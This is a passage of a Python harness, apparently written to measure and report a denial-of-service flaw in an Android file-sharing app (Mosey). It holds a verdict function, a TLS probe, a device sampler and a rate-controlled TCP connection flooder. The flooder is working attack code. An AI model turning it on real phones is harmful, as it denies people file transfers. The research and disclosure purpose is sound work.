    Returns (verdict, knee, plateau, text) where verdict is one of
    "CONFIRMED", "PARTIAL", "NOT OBSERVED", "INSUFFICIENT DATA".
    """
    notes = notes or []
    lines = []
    usable = [r for r in rows if r.get("achieved_rate") is not None]
    if not usable:
        return ("INSUFFICIENT DATA", None, None,
                "No rate step produced usable data, so nothing can be concluded.\n")

    # C1 and C2: is the work stuck in one thread?
    sat_rows = [r for r in usable
                if (r.get("busiest_cpu_pct") or 0) >= SATURATED_THREAD_PCT]
    conc_rows = []
    for r in sat_rows:
        proc = r.get("proc_cpu_pct") or 0.0
        busiest = r.get("busiest_cpu_pct") or 0.0
        ratio = (busiest / proc) if proc > 0 else 0.0
        if ratio >= CONCENTRATION_RATIO and (r.get("threads_over_50") or 0) <= 2.5:
            conc_rows.append((r, ratio))

    # C3: find the knee, and the ceiling.
    #
    # Read this carefully, because the obvious measure is the wrong one. A
    # completed TCP handshake does not mean the application accepted anything:
    # the kernel completes handshakes into the accept queue whether or not user
    # space ever calls accept(), up to the backlog limit. So the count of
    # successful connects keeps tracking the offered rate for a while after the
    # app has stopped coping, and taking it at face value would put the knee
    # too high and hide the effect.
    #
    # Two better signals are used instead, in order of preference:
    #   1. The service rate measured by timing the accept queue draining once
    #      the load stops. That is the application's real accept throughput.
    #   2. Failing that, the plateau in the connect rate, which does eventually
    #      appear once the backlog is full and the kernel starts refusing.
    # The knee is then the highest offered rate at which the app both kept up
    # AND kept its accept queue empty. A growing queue means it is already
    # behind, whatever the connect counter says.
    # Complete drains, where the queue was seen to empty, are the trustworthy
    # measurements: reaching zero proves nothing was still arriving. Partial
    # drains are used only if there are no complete ones, and they understate
    # the rate because stragglers from the load are still landing.
    complete = [r["served_rate"] for r in usable
                if r.get("served_rate") is not None and r.get("drain_complete")]
    partial = [r["served_rate"] for r in usable
               if r.get("served_rate") is not None and not r.get("drain_complete")]
    served = complete or partial
    service_ceiling = median(served) if served else None

    knee = None
    for r in sorted(usable, key=lambda x: x["offered_rate"]):
        off = r["offered_rate"]
        ach = r["achieved_rate"]
        # A missing measurement is not the same as an empty queue. Reading
        # None as 0 used to push the knee upwards silently whenever ss gave
        # nothing back, which is precisely when we are least entitled to a
        # confident number.
        qm = r.get("accept_queue_med")
        queue_ok = (qm is not None and qm <= 1)
        if off > 0 and ach >= KEEPING_UP_RATIO * off and queue_ok:
            knee = off
    max_offered = max(r["offered_rate"] for r in usable)
    above = [r for r in usable if knee is not None and r["offered_rate"] > knee]
    plateau = service_ceiling
    if plateau is None:
        plateau = mean([r["achieved_rate"] for r in above]) if above else None
    max_achieved = max(r["achieved_rate"] for r in usable)
    # "It stopped keeping up" is true if either the connect rate flattened well
    # below what was offered, or the accept queue backed up while it did not.
    queue_backed_up = any((r.get("accept_queue_max") or 0) >= 5 for r in usable)
    queue_blind = all(r.get("accept_queue_med") is None for r in usable)
    flattened = (plateau is not None and max_offered > 0
                 and (max_achieved < 0.6 * max_offered
                      or (queue_backed_up and plateau < 0.6 * max_offered)))

    # H3: did the well-behaved client stall? Two ways for that to be true, and
    # both count. Either the probe gave up without an answer, or it was still
    # answered but only after a wait that no user would sit through. Judging on
    # timeouts alone would call a twenty-fold latency blowout a pass, purely
    # because the probe timeout happened to be generous.
    # Is the probe a working instrument at all? It has to be shown to work
    # when nothing is wrong, or a failure under load means nothing.
    #
    # On 10 August it was answered zero times at every rate including the idle
    # baseline, because the ClientHello it sent could not be negotiated by a
    # TLS 1.3-only listener. The run still printed "legitimate transfers
    # stall: Observed", on the strength of four timeouts at a rate where the
    # instrument had never once worked. That is the single worst defect this
    # script has had.
    idle_rows = [r for r in rows if (r.get("offered_rate") or 0) == 0]
    probe_baseline_ok = any((r.get("probe_responded") or r.get("probe_ok") or 0) > 0
                            for r in (idle_rows or usable))
    timed_out = any((r.get("probe_timeout") or 0) > 0
                    and (r.get("offered_rate") or 0) > (knee or 0) for r in usable)
    lats = [r.get("probe_p50_ms") for r in usable if r.get("probe_p50_ms") is not None]
    best_lat = min(lats) if lats else None
    worst_lat = max(lats) if lats else None
    inflated = (best_lat is not None and worst_lat is not None
                and best_lat > 0
                and (worst_lat >= 10 * best_lat or worst_lat >= 2000.0))
    # Response latency, counting a close as a response. This is the honest
    # curve: it rose from about 0.22 s to 3.0 s between 4 and 8 conn/s on
    # 10 August and nothing in the output showed it.
    rlats = [r.get("probe_resp_p50_ms") for r in usable
             if r.get("probe_resp_p50_ms") is not None]
    r_best, r_worst = (min(rlats), max(rlats)) if rlats else (None, None)
    resp_inflated = (r_best is not None and r_best > 0
                     and (r_worst >= 10 * r_best or r_worst >= 2000.0))
    stalled = probe_baseline_ok and (timed_out or inflated or resp_inflated)
    worst_probe = max([r.get("probe_max_ms") or 0 for r in usable] or [0])

    c1 = bool(sat_rows)
    c2 = bool(conc_rows) and (cores or 1) > 1
    c3 = flattened
    # This band spans a factor of four, which is loose. It is deliberately
    # loose, because the anchor is one published timing on a different phone.
    # It is a sanity check, not a quantitative confirmation, and the text
    # below now says so and prints the bounds so nobody can quote it as more.
    band_lo, band_hi = 0.5 * PREDICTED_CAPACITY_CPS, 2.0 * PREDICTED_CAPACITY_CPS
    c4 = plateau is not None and band_lo <= plateau <= band_hi
    # c5 is the only condition a reviewer will care about: did a well-behaved
    # client actually suffer? Everything above describes the service's internal
    # throughput, which is interesting but is not a denial of service.
    #
    # This was computed and then thrown away until 10 August, so the script
    # could print CONFIRMED for a run in which every probe was answered
    # promptly. That would have been a claim we could not defend, and it is
    # exactly the kind of thing that sinks a submission.
    c5 = stalled

    score = sum([c1, c2, c3, c4, c5])
    if score == 5:
        verdict = "CONFIRMED"
    elif c5 and score >= 3:
        # a real client was affected, but the mechanism is not fully pinned down
        verdict = "PARTIAL"
    elif score >= 3:
        # the service slowed, but nobody was denied anything. Say so.
        verdict = "THROUGHPUT LIMIT, NO DENIAL OF SERVICE"
    elif score >= 2:
        verdict = "PARTIAL"
    else:
        verdict = "NOT OBSERVED"

    lines.append("CONCLUSION")
    lines.append("==========")
    lines.append("")
    lines.append("Head-of-line signature: %s" % verdict)
    lines.append("")
    lines.append("What was predicted, and what happened:")
    lines.append("")
    lines.append("  Prediction 1: one thread saturates while other cores idle.")
    if c1:
        best = max(sat_rows, key=lambda r: r.get("busiest_cpu_pct") or 0)
        lines.append("    Observed. At %d conn/s the busiest thread (%s) reached %.1f per cent"
                     % (best["offered_rate"], best.get("busiest_comm") or "?",
                        best.get("busiest_cpu_pct") or 0))
        lines.append("    of one core, while the whole process used %.1f per cent out of a"
                     % (best.get("proc_cpu_pct") or 0))
        lines.append("    theoretical %d per cent across %s cores."
                     % (100 * (cores or 1), cores or "?"))
    else:
        lines.append("    NOT observed. No offered rate pinned any single thread above %.0f"
                     % SATURATED_THREAD_PCT)
        lines.append("    per cent of one core. That is inconsistent with a blocking keygen")
        lines.append("    on the accept path, and the hypothesis should be revisited.")
    lines.append("")
    lines.append("  Prediction 2: the load is concentrated, not spread (blocking, not exhaustion).")
    if c2:
        r, ratio = max(conc_rows, key=lambda t: t[1])
        lines.append("    Observed. At %d conn/s the busiest thread accounted for %.0f per cent"
                     % (r["offered_rate"], 100 * ratio))
        lines.append("    of all CPU the process used, and only %.1f thread(s) exceeded 50 per cent."
                     % (r.get("threads_over_50") or 0))
        lines.append("    On a %s core device that means the other cores sat idle while the" % (cores or "?"))
        lines.append("    app was unable to serve. This is head-of-line blocking, not CPU exhaustion.")
    elif (cores or 1) <= 1:
        lines.append("    Cannot distinguish. The device reports a single core, so concentration")
        lines.append("    of load in one thread proves nothing about parallelism.")
    else:
        lines.append("    NOT observed. CPU was spread across several threads, which points at")
        lines.append("    ordinary CPU exhaustion rather than a single blocked accept loop.")
    lines.append("")
    lines.append("  Prediction 3: legitimate transfers stall.")
    if not probe_baseline_ok:
        lines.append("    CANNOT BE JUDGED. The probe was never answered even when the app")
        lines.append("    was completely idle, so it is not a working instrument and nothing")
        lines.append("    it did under load can be read as a denial of service. Anything")
        lines.append("    below about a legitimate client is void. Fix the probe and rerun.")
    elif stalled:
        lines.append("    Observed.")
        if timed_out:
            lines.append("    Above the knee, well-behaved probe connections that sent a normal")
            lines.append("    TLS ClientHello received no reply at all before giving up.")
        if inflated:
            lines.append("    Time for a normal client to get its first byte back rose from")
            lines.append("    %.0f ms under light load to %.0f ms, a factor of %.0f."
                         % (best_lat, worst_lat, worst_lat / best_lat))
        lines.append("    Worst observed time to first response byte: %.0f ms." % worst_probe)
        lines.append("    This is what a real person would experience as the phone simply not")
        lines.append("    receiving files any more.")
    else:
        lines.append("    NOT observed. Probe connections kept getting answers promptly")
        lines.append("    throughout, so whatever load was applied did not deny service to a")
        lines.append("    normal client.")
    lines.append("")
    if queue_blind:
        lines.append("  CAVEAT: the accept queue could not be read at any offered rate, so the")
        lines.append("  knee below rests on the connect rate alone. The kernel completes the")
        lines.append("  handshake whether or not the application ever accepts, so that number")
        lines.append("  flatters the application. Treat the knee as an upper bound.")
        lines.append("")
    lines.append("  Prediction 4: the knee sits at four to five connections per second.")
    if knee is not None:
        lines.append("    Highest offered rate served in full with an empty accept queue:")
        lines.append("    %.0f conn/s." % knee)
    else:
        lines.append("    No offered rate was served in full, not even the lowest one tried.")
    if service_ceiling is not None:
        lines.append("    Service rate measured by timing the accept queue draining after")
        lines.append("    the load stopped: %.2f conn/s (median of %d %s measurement(s),"
                     % (service_ceiling, len(served),
                        "complete-drain" if complete else "partial-drain"))
        lines.append("    range %.2f to %.2f). This is the application's real accept"
                     % (min(served), max(served)))
        lines.append("    throughput, not just the rate at which the kernel completed")
        lines.append("    handshakes on its behalf.")
        if not complete:
            lines.append("    No queue was seen to empty inside a recovery window, so this is a")
            lines.append("    lower bound. A longer --recovery would tighten it.")
    if plateau is not None:
        lines.append("    Sustained ceiling: %.2f conn/s." % plateau)
        lines.append("    Predicted from KeyDroid (RSA-2048 at %.2f s per key): %.2f conn/s."
                     % (KEYDROID_RSA2048_SECONDS, PREDICTED_CAPACITY_CPS))
        delta = plateau - PREDICTED_CAPACITY_CPS
        lines.append("    Difference: %+.2f conn/s (%s the range %.2f to %.2f)."
                     % (delta, "inside" if c4 else "OUTSIDE", band_lo, band_hi))
        lines.append("    That range spans a factor of four and the anchor timing was measured")
        lines.append("    on a different handset, so treat this as a sanity check and not as a")
        lines.append("    quantitative confirmation of the key-generation cost.")
    else:
        lines.append("    No plateau could be computed, because every rate tried was served in full.")
    lines.append("")
    lines.append("  Payload independence: the load generator sent ZERO application bytes. Every")
    lines.append("  connection was opened and closed without a single byte of payload, so any")
    lines.append("  knee found here cannot depend on payload size. Cost is per connection.")
    lines.append("")

    lines.append("In plain English:")
    lines.append("")
    if verdict == "CONFIRMED":
        lines.append("  Mosey stops answering the door at around %s connections per second."
                     % (fmt(plateau, "%.1f")))
        lines.append("  It does not run out of CPU. It runs out of one thread. The phone's other")
        lines.append("  cores are idle the whole time while a single loop grinds out a 2048-bit")
        lines.append("  RSA key for every stranger that connects, before it has read a byte from")
        lines.append("  them and before anyone has tapped Accept. A laptop opening and closing")
        lines.append("  empty TCP connections a few times a second is enough to make the phone")
        lines.append("  unable to receive files from anybody.")
    elif verdict == "PARTIAL":
        lines.append("  Some of the signature is there but not all of it. The numbers above say")
        lines.append("  which parts held up. Do not report this as a confirmed head-of-line")
        lines.append("  result. Keep the whole output directory; it holds the reason.")
    elif verdict == "NOT OBSERVED":
        lines.append("  The head-of-line signature did NOT appear in this run. Either the build")
        lines.append("  under test does not have the blocking keygen on the accept path, or the")
        lines.append("  load never reached the listener (check the transport line in the")
        lines.append("  transcript), or something else intervened. This is a real result and it")
        lines.append("  should be reported as such, not quietly rerun until it goes the other way.")
    else:
        lines.append("  Not enough data was collected to say anything either way.")
    lines.append("")
    if notes:
        lines.append("Caveats recorded during this run:")
        for n in notes:
            lines.append("  * %s" % n)
        lines.append("")
    return (verdict, knee, plateau, "\n".join(lines))


# ---------------------------------------------------------------------------
# The load generator. Non-blocking connects driven by one selector, so that
# offering 64 connections per second does not require 320 laptop threads.
# ---------------------------------------------------------------------------


class LoadStats:
    """Cumulative counters, read once per second by the sampler to make deltas."""

    def __init__(self):
        """Start every counter at zero, under one lock.

        The counters are mutually exclusive outcomes for one offered
        connection, so they sum to ``attempted`` and each one has a distinct
        meaning documented beside it.
        """
        self.lock = threading.Lock()
        self.attempted = 0
        self.connected = 0    # TCP handshake completed
        self.accepted = 0     # connected and not immediately closed by the far end
        self.eof = 0          # connected then immediately closed (a refusal in disguise)
        self.refused = 0      # ECONNREFUSED / RST
        self.timeout = 0      # no completion within the connect timeout
        self.neterr = 0       # unreachable, reset, other network errors
        self.localerr = 0     # our own laptop ran out of file descriptors etc.
        self.connect_ms = []  # time to complete the TCP handshake

    def snapshot(self):
        """Take a consistent copy of every counter.

        Returns:
            A dict of counter name to value, read under the lock so that the
            outcomes in one snapshot are consistent with each other even
            though the load generator is still running.
        """
        with self.lock:
            return {
                "attempted": self.attempted,
                "connected": self.connected,
                "accepted": self.accepted,
                "eof": self.eof,
                "refused": self.refused,
                "timeout": self.timeout,
                "neterr": self.neterr,
                "localerr": self.localerr,
            }

    def bump(self, field, n=1):
        """Increment one counter under the lock.

        Args:
            field: the counter's attribute name.
            n: the amount to add. Default 1.
        """
        with self.lock:
            setattr(self, field, getattr(self, field) + n)


class LoadGenerator(threading.Thread):
    """Offer connections at a fixed rate for a fixed time, sending no bytes.

    The connection lifecycle deliberately mirrors what the vulnerability needs
    and nothing more: SYN, wait for the handshake, look for an immediate close,
    then close. No TLS, no HTTP, no payload. Mosey has already paid for the RSA
    key by the time we hang up, because Lctn;->c calls Lbqy;->b at instruction
    72, before any read.

    The short EOF grace window exists because when the load is tunnelled over
    `adb forward`, the laptop's TCP handshake completes against the local adb
    server rather than against the phone; a device-side refusal then shows up
    as an immediate close rather than as ECONNREFUSED. Counting that separately
    keeps the achieved-rate figure honest on either transport.
    """

    def __init__(self, addrinfo, rate, duration, stats,
                 connect_timeout=DEFAULT_CONNECT_TIMEOUT_S,
                 eof_grace=DEFAULT_EOF_GRACE_S,
                 max_inflight=DEFAULT_MAX_INFLIGHT):
        """Configure one rate step of the sweep.

        Args:
            addrinfo: the resolved target, as returned by getaddrinfo.
            rate: offered connections per second.
            duration: seconds to offer that rate for.
            stats: the Stats object to count outcomes into.
            connect_timeout: seconds after which a pending connect counts as
                a timeout.
            eof_grace: seconds to watch a connected socket for an immediate
                close by the far end.
            max_inflight: cap on simultaneously pending connections, a local
                file-descriptor safety valve rather than an experimental
                parameter.
        """
        super().__init__(daemon=True, name="load-%s" % rate)
        self.addrinfo = addrinfo
        self.rate = float(rate)
        self.duration = float(duration)
        self.stats = stats
        self.connect_timeout = connect_timeout
        self.eof_grace = eof_grace
        self.max_inflight = max_inflight
        self.stop_flag = threading.Event()
        self.fatal = None

    def _new_socket(self):
        """Create one non-blocking socket for the configured target.

        Returns:
            A ``(socket, sockaddr)`` pair. Non-blocking is required because
            the whole rate step is driven from one selector loop.
        """
        family, socktype, proto, _canon, sockaddr = self.addrinfo
        s = socket.socket(family, socktype, proto)
        s.setblocking(False)
        return s, sockaddr

    def run(self):
        """Offer connections at the configured rate until the duration expires.

        One selector loop launches a connection every ``1 / rate`` seconds and
        services the pending ones, classifying each into exactly one outcome
        on the Stats object. Returns when the duration has elapsed or ``stop``
        has been called.
        """
        sel = selectors.DefaultSelector()
        pending = {}     # fileobj -> dict(start, phase)
        start = time.monotonic()
        deadline = start + self.duration
        interval = 1.0 / self.rate if self.rate > 0 else 1e9
        next_launch = start
        try:
            while not self.stop_flag.is_set():
                now = time.monotonic()
                launching = now < deadline
                if not launching and not pending:
                    break
                # --- launch everything that has come due -------------------
                launched = 0
                while (launching and now >= next_launch
                       and len(pending) < self.max_inflight
                       and launched < 256):
                    next_launch += interval
                    launched += 1
                    self.stats.bump("attempted")
                    try:
                        s, sockaddr = self._new_socket()
                    except OSError as exc:
                        self.stats.bump("localerr")
                        if exc.errno in (errno.EMFILE, errno.ENFILE):
                            time.sleep(0.01)
                        continue
                    try:
                        rc = s.connect_ex(sockaddr)
                    except OSError as exc:
                        self.stats.bump("neterr")
                        s.close()
                        continue
                    if rc in (0,):
                        # Connected instantly (loopback via adb forward often does).
                        pending[s] = {"start": now, "phase": "eof", "conn_at": now}
                        self.stats.bump("connected")
                        self.stats.connect_ms.append(0.0)
                        if self.eof_grace <= 0:
                            self.stats.bump("accepted")
                            s.close()
                            del pending[s]
                            continue
                        sel.register(s, selectors.EVENT_READ, pending[s])
                    elif rc in (errno.EINPROGRESS, errno.EALREADY, errno.EWOULDBLOCK,
                                getattr(errno, "EAGAIN", 11)):
                        pending[s] = {"start": now, "phase": "connect"}
                        sel.register(s, selectors.EVENT_WRITE, pending[s])
                    elif rc == errno.ECONNREFUSED:
                        self.stats.bump("refused")
                        s.close()
                    else:
                        self.stats.bump("neterr")
                        s.close()
                    now = time.monotonic()
                if launching and len(pending) >= self.max_inflight:
                    # We are the bottleneck, not the phone. Say so loudly.
                    self.stats.bump("localerr")

                # --- service completions ----------------------------------
                timeout = 0.02
                if launching:
                    timeout = max(0.0, min(0.05, next_launch - time.monotonic()))
                events = sel.select(timeout)
                for key, mask in events:
                    s = key.fileobj
                    meta = key.data
                    if meta.get("phase") == "connect":
                        err = s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR)
                        now2 = time.monotonic()
                        if err == 0:
                            self.stats.bump("connected")
                            self.stats.connect_ms.append((now2 - meta["start"]) * 1000.0)
                            if self.eof_grace <= 0:
                                self.stats.bump("accepted")
                                sel.unregister(s)
                                s.close()
                                pending.pop(s, None)
                                continue
                            meta["phase"] = "eof"
                            meta["conn_at"] = now2
                            sel.modify(s, selectors.EVENT_READ, meta)
                        else:
                            if err == errno.ECONNREFUSED:
                                self.stats.bump("refused")
                            else:
                                self.stats.bump("neterr")
                            sel.unregister(s)
                            s.close()
                            pending.pop(s, None)
                    else:
                        # Readable during the grace window means the far end
                        # closed or reset. We never sent anything, so a real
                        # server has nothing to say yet, and how QUICKLY it
                        # closed is what distinguishes the two cases: a close
                        # within EOF_FAST_S was never serviced (no keygen fits
                        # in that time), whereas a later close is the app having
                        # accepted us, done the work, and hung up because no
                        # request arrived. See EOF_FAST_S.
                        try:
                            data = s.recv(1)
                        except OSError:
                            data = b""
                        held = time.monotonic() - meta.get("conn_at", meta["start"])
                        if data == b"" and held < EOF_FAST_S:
                            self.stats.bump("eof")
                        else:
                            self.stats.bump("accepted")
                        sel.unregister(s)
                        s.close()
                        pending.pop(s, None)

                # --- age out ------------------------------------------------
                now3 = time.monotonic()
                for s in list(pending.keys()):
                    meta = pending[s]
                    if meta["phase"] == "connect":
                        if now3 - meta["start"] >= self.connect_timeout:
                            self.stats.bump("timeout")
                            try:
                                sel.unregister(s)
                            except Exception:
                                pass
                            s.close()
                            pending.pop(s, None)
                    else:
                        if now3 - meta["conn_at"] >= self.eof_grace:
                            # Stayed open through the grace window: the far end
                            # kept it, so it counts as served.
                            self.stats.bump("accepted")
                            try:
                                sel.unregister(s)
                            except Exception:
                                pass
                            s.close()
                            pending.pop(s, None)
        except Exception as exc:  # never let a load thread take the run down
            self.fatal = "%s: %s" % (type(exc).__name__, exc)
        finally:
            for s in list(pending.keys()):
                try:
                    sel.unregister(s)
                except Exception:
                    pass
                try:
                    s.close()
                except Exception:
                    pass
            sel.close()

    def stop(self):
        """Ask the load loop to finish at its next iteration."""
        self.stop_flag.set()


# ---------------------------------------------------------------------------
# The probe: one polite, well-behaved client. This is the direct test of H3.
# ---------------------------------------------------------------------------


def build_client_hello(server_name="mosey.local"):
    """Hand-rolled minimal TLS 1.2 ClientHello.

    We do not want a TLS library here: Mosey's listener may demand a client
    certificate, and a stdlib handshake would fail for reasons that have
    nothing to do with timing. All we need is a record that any TLS server is
    obliged to answer, with either a ServerHello or an Alert. Either way the
    first response BYTE is what we time, and that byte cannot be produced until
    the selector thread has actually accepted and serviced our connection.
    """
    def ext(etype, body):
        """Wrap one TLS extension body in its type and length header.

        Args:
            etype: the extension type number.
            body: the extension body bytes.

        Returns:
            The encoded extension.
        """
        return struct.pack("!HH", etype, len(body)) + body

    exts = b""
    if server_name:
        name = server_name.encode("ascii", "ignore")
        sni_entry = b"\x00" + struct.pack("!H", len(name)) + name
        exts += ext(0x0000, struct.pack("!H", len(sni_entry)) + sni_entry)
    groups = struct.pack("!HHHH", 0x001d, 0x0017, 0x0018, 0x0019)  # x25519, P-256/384/521
    exts += ext(0x000a, struct.pack("!H", len(groups)) + groups)
    exts += ext(0x000b, b"\x01\x00")  # ec_point_formats: uncompressed
    sigalgs = struct.pack("!HHHHHH", 0x0403, 0x0804, 0x0401, 0x0503, 0x0805, 0x0201)
    exts += ext(0x000d, struct.pack("!H", len(sigalgs)) + sigalgs)
    exts += ext(0x0016, b"")          # encrypt_then_mac
    exts += ext(0x0017, b"")          # extended_master_secret
    # supported_versions, offering TLS 1.3 first and then 1.2.
    #
    # This was missing until 10 August and it is why the probe never once
    # received an answer, at any load, including against a completely idle
    # app. The listener pins itself to TLS 1.3 only. A ClientHello that offers
    # nothing but 1.2 suites and carries no supported_versions extension has
    # nothing for a 1.3-only server to negotiate, so the connection was simply
    # closed every time. The instrument that was supposed to demonstrate the
    # denial of service could never have worked.
    exts += ext(0x002b, b"\x04" + struct.pack("!HH", 0x0304, 0x0303))
    # key_share with an x25519 entry, so a 1.3 server can reply in one round
    # trip rather than asking for a retry.
    ks = struct.pack("!HH", 0x001d, 32) + os.urandom(32)
    exts += ext(0x0033, struct.pack("!H", len(ks)) + ks)

    suites = struct.pack(
        "!HHHHHHHHHHH",
        0x1301, 0x1302, 0x1303,                      # the three TLS 1.3 suites
        0xc02b, 0xc02f, 0xc02c, 0xc030, 0x009c, 0x009d, 0x002f, 0x0035)
    body = (b"\x03\x03"
            + os.urandom(32)
            + b"\x00"                                   # empty session id
            + struct.pack("!H", len(suites)) + suites
            + b"\x01\x00"                               # null compression only
            + struct.pack("!H", len(exts)) + exts)
    handshake = b"\x01" + struct.pack("!I", len(body))[1:] + body
    return b"\x16\x03\x01" + struct.pack("!H", len(handshake)) + handshake


class Prober(threading.Thread):
    """Every N seconds, behave like a real AirDrop sender and time the answer.

    Records (wall_time, connect_ms, first_byte_ms or None). A None means the
    server never said anything before the timeout, which is precisely what
    "legitimate transfers stall" looks like from the outside.
    """

    def __init__(self, addrinfo, interval=DEFAULT_PROBE_INTERVAL_S,
                 timeout=DEFAULT_PROBE_TIMEOUT_S):
        """Configure the well-behaved client that stands in for legitimate use.

        Args:
            addrinfo: the resolved target, as returned by getaddrinfo.
            interval: seconds between probes.
            timeout: seconds to wait for the far end to do anything at all.
        """
        super().__init__(daemon=True, name="probe")
        self.addrinfo = addrinfo
        self.interval = interval
        self.timeout = timeout
        self.stop_flag = threading.Event()
        self.lock = threading.Lock()
        self.records = []   # list of dicts

    def one_probe(self):
        """Make one polite connection, speak TLS, and time the response.

        Returns:
            The record appended to ``self.records``: the wall-clock time, the
            connect latency, the first-byte latency where one arrived, the
            response latency, and the outcome. ``response_ms`` is the measure
            that matters: it is time until the far end did anything at all,
            a byte or a close, both of which require the accept loop to have
            reached this connection.
        """
        family, socktype, proto, _canon, sockaddr = self.addrinfo
        rec = {"t": time.time(), "connect_ms": None, "first_byte_ms": None,
               # How long until the server did ANYTHING at all: sent a byte, or
               # closed on us. Both require the accept loop to have reached our
               # connection, so both measure service latency. Timing only the
               # first byte threw away 106 of 110 observations on 10 August.
               "response_ms": None, "outcome": "unknown"}
        s = socket.socket(family, socktype, proto)
        s.settimeout(self.timeout)
        t0 = time.monotonic()
        try:
            s.connect(sockaddr)
            rec["connect_ms"] = (time.monotonic() - t0) * 1000.0
            s.sendall(build_client_hello())
            data = s.recv(1)
            if data:
                rec["first_byte_ms"] = (time.monotonic() - t0) * 1000.0
                rec["response_ms"] = rec["first_byte_ms"]
                rec["outcome"] = "answered"
            else:
                rec["response_ms"] = (time.monotonic() - t0) * 1000.0
                rec["outcome"] = "closed"
        except socket.timeout:
            rec["outcome"] = "timeout"
        except ConnectionRefusedError:
            rec["outcome"] = "refused"
        except OSError as exc:
            rec["outcome"] = "error:%s" % (exc.errno,)
        finally:
            try:
                s.close()
            except Exception:
                pass
        with self.lock:
            self.records.append(rec)
        return rec

    def run(self):
        """Probe every ``interval`` seconds until stopped.

        A probe that raises is swallowed: the probe is an instrument, and an
        instrument failing must not end the experiment it is measuring.
        """
        while not self.stop_flag.is_set():
            try:
                self.one_probe()
            except Exception:
                pass
            self.stop_flag.wait(self.interval)

    def stop(self):
        """Ask the probe loop to finish at its next iteration."""
        self.stop_flag.set()

    def take(self, since_t):
        """Return the probe records taken since a given moment.

        Args:
            since_t: wall-clock time. Records at or after it are returned.

        Returns:
            The matching records, so that each rate step can report the
            probes that ran during it.
        """
        with self.lock:
            return [r for r in self.records if r["t"] >= since_t]


# ---------------------------------------------------------------------------
# The sampler: per-thread CPU, accept queue depth, battery and temperature,
# once per second, in ONE adb round trip so the sampling itself stays cheap.
# ---------------------------------------------------------------------------


class Sampler(threading.Thread):
    """Read per-thread CPU, accept-queue depth, battery and temperature.

    One adb round trip per sample carries every reading, so that the cost of
    measuring stays small next to the thing being measured. Above
    HEAVY_THREAD_COUNT threads the per-thread enumeration is thinned, because
    a process with thousands of threads would otherwise make the sampler
    saturate the same debug channel the load may be travelling over.
    """

    def __init__(self, adb, pid, port, batt_path, clk_tck, csv_writer,
                 stats, prober, hz=DEFAULT_SAMPLE_HZ, on_note=None):
        """Configure the sampling thread.

        Args:
            adb: the Adb wrapper to read the handset through.
            pid: the process under test.
            port: the listening port whose accept queue is watched.
            batt_path: sysfs path for battery current, from
                find_battery_path, or None if none was found.
            clk_tck: the kernel clock tick, needed to turn jiffies into
                seconds. CLK_TCK_FALLBACK is used if the handset will not say.
            csv_writer: the CsvWriter each sample is written to.
            stats: the Stats object, so load counters land in the same row.
            prober: the Prober, so probe outcomes land in the same row.
            hz: samples per second. Default DEFAULT_SAMPLE_HZ.
            on_note: callback for a one-line note about a sampling problem.
        """
        super().__init__(daemon=True, name="sampler")
        self.adb = adb
        self.pid = pid
        self.port = port
        self.batt_path = batt_path
        self.clk_tck = clk_tck
        self.csv = csv_writer
        self.stats = stats
        self.prober = prober
        self.period = 1.0 / hz
        self.stop_flag = threading.Event()
        self.on_note = on_note or (lambda s: None)

        self.phase = "init"
        self.offered_rate = 0
        self.t0 = time.time()

        self._prev_tasks = None
        self._prev_proc = None
        self._prev_time = None
        self._prev_counts = None
        self._prev_probe_n = 0
        self._threads_last = 0
        self._task_skip = 0
        self._prev_cpu = None
        self.samples = []          # per-sample dicts, consumed by the summariser
        self.device_lost = False
        self.consecutive_failures = 0

    # -- device-side command ------------------------------------------------

    def _command(self):
        """One shell line that collects everything for this second.

        grep -H prints "<path>:<contents>", which gives us the tid straight
        from the path and costs one process instead of one per file.

        pid may be None, because the app can die under load or may never have
        been running. In that case the CPU sections are simply skipped and the
        rest of the sample (accept queue, battery, temperature) is still taken,
        so the record of what happened stays continuous.
        """
        parts = ["echo __PROC__"]
        if self.pid:
            parts += ["cat /proc/%d/stat 2>/dev/null" % self.pid, "echo __TASK__"]
            # Enumerating every thread is the expensive part, and Mosey spawns
            # roughly one thread per connection. On 10 August it reached 2,239
            # threads, the per-second command started returning about 800 kB,
            # and the sampler timed out 27 times in a row and went blind for
            # the last four minutes of the run. Two changes:
            #
            #   cat rather than grep -H, which drops a 35-character path from
            #   every line (the thread id is field 1 of the line anyway), and
            #
            #   when the process is very threaded, enumerate only every Nth
            #   second. The whole-process total and the accept queue are both
            #   cheap and are still taken every second, so the record stays
            #   continuous even when the per-thread detail is thinned.
            if self._threads_last > HEAVY_THREAD_COUNT:
                self._task_skip = (self._task_skip + 1) % TASK_SAMPLE_EVERY
            else:
                self._task_skip = 0
            if self._task_skip == 0:
                parts += ["cat /proc/%d/task/*/stat 2>/dev/null" % self.pid]
        else:
            parts += ["echo __TASK__"]
        parts += [
            "echo __THERM__",
            "grep -H . /sys/class/thermal/thermal_zone*/temp 2>/dev/null",
        ]
        if self.batt_path:
            parts += ["echo __BATT__", "grep -H . %s 2>/dev/null" % self.batt_path]
        else:
            parts += ["echo __BATT__"]
        parts += [
            # The whole device, one small line per core. Until 10 August the
            # only CPU figure recorded was the app's own, so "the other seven
            # cores sat idle" was an inference from one process's total rather
            # than an observation. This is about 400 bytes per second.
            "echo __CPU__",
            "grep -E '^cpu' /proc/stat 2>/dev/null",
            "echo __SS__",
            "ss -ltn 2>/dev/null | grep -F ':%d' " % self.port,
            "echo __END__",
        ]
        return "; ".join(parts)

    @staticmethod
    def _split_sections(text):
        """Split one batched shell reply into its named sections.

        The sampler issues every read in a single command whose parts are
        separated by ``__NAME__`` marker lines, so that one adb round trip
        carries the whole sample.

        Args:
            text: the combined stdout of the batched command.

        Returns:
            A dict of section name to its list of lines. A section that
            produced no output is present and empty, which is what lets the
            caller tell "read nothing" from "did not read".
        """
        out = {}
        cur = None
        for line in text.splitlines():
            s = line.strip()
            if s.startswith("__") and s.endswith("__"):
                cur = s.strip("_")
                out[cur] = []
                continue
            if cur:
                out[cur].append(line)
        return {k: "\n".join(v) for k, v in out.items()}

    # -- one sample ---------------------------------------------------------

    def sample_once(self):
        """Take one complete sample and write it as a CSV row.

        Returns:
            The row written, or None if the handset went away, in which case
            ``device_lost`` is set and the sampling thread stops. A lost
            handset is an interrupted run, not a measurement of zero.
        """
        try:
            rc, out, err = self.adb.shell(self._command(), timeout=8.0)
        except DeviceLost as exc:
            self.device_lost = True
            self.on_note("Device lost during sampling: %s" % exc)
            return None
        except AdbMissing as exc:
            self.device_lost = True
            self.on_note("adb vanished during sampling: %s" % exc)
